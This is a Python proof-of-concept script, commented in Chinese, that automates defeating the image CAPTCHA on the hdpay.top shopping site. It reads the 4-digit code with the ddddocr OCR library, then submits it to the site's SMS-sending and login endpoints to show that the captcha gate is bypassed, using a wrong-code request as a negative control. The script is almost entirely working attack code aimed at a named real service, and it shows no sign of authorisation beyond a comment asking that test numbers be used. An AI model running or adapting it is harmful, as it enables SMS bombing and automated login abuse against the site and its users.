#!/usr/bin/env python3
# hdmall/hdpay.top 买家商城 4 位 PNG 图片码 —— ddddocr 离线识别 + 认证/发码接口自动化验证
# 依赖: pip install requests ddddocr
# 合规: 仅用随机不存在号码验证，勿对真实用户发码；单入口少量样本即可
import time, json, requests, ddddocr

H    = "https://hdpay.top"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
TEST_PHONE = "12345"          # /sendMessage 不校验号码格式
TEST_LOGIN = "19999999996"    # 任意 11 位随机号

S = requests.Session()
S.trust_env = False           # 关键：不走系统代理，否则 Cookie/回包会被污染
S.headers.update({"User-Agent": UA, "Accept": "*/*"})

ocr = ddddocr.DdddOcr(show_ad=False)

def get_captcha():
    """从 /verificationCode 取 4 位 PNG 码并在同一 SESSION 内识别"""
    r = S.get(f"{H}/verificationCode", params={"time": int(time.time() * 1000)})
    assert r.status_code == 200 and r.headers.get("Content-Type", "").startswith("image/png"), r.headers
    code = ocr.classification(r.content)
    return code

# ---- 1) 发码接口：验证图形码闸门可被 OCR 越过 ----
code = get_captcha()
r = S.post(f"{H}/sendMessage", params={"phone": TEST_PHONE, "verifyCode": code})
print("[sendMessage] OCR =", code, "->", r.status_code, r.text)          # 期望 {"returnCode":"00","returnMsg":"成功"}

# 阴性对照：错误图形码应被拒
code = "@@@@"   # 故意错
r = S.post(f"{H}/sendMessage", params={"phone": TEST_PHONE, "verifyCode": code})
print("[sendMessage-bad] ->", r.status_code, r.text)                     # 期望 {"retCode":"1","retMsg":"图形验证码错误"}

# ---- 2) 登录取码接口：越过图形码门进入动态码校验 ----
code = get_captcha()
r = S.post(f"{H}/mallLogin", params={
    "phone": TEST_LOGIN, "code": "123456", "loginType": 1, "verifyCode": code})
print("[mallLogin] OCR =", code, "->", r.status_code, r.text)            # 期望 {"returnCode":"1","returnMsg":"动态码错误"}

# 判据: 由「图形验证码错误」变为「动态码错误」= 图形码闸门已被自动通过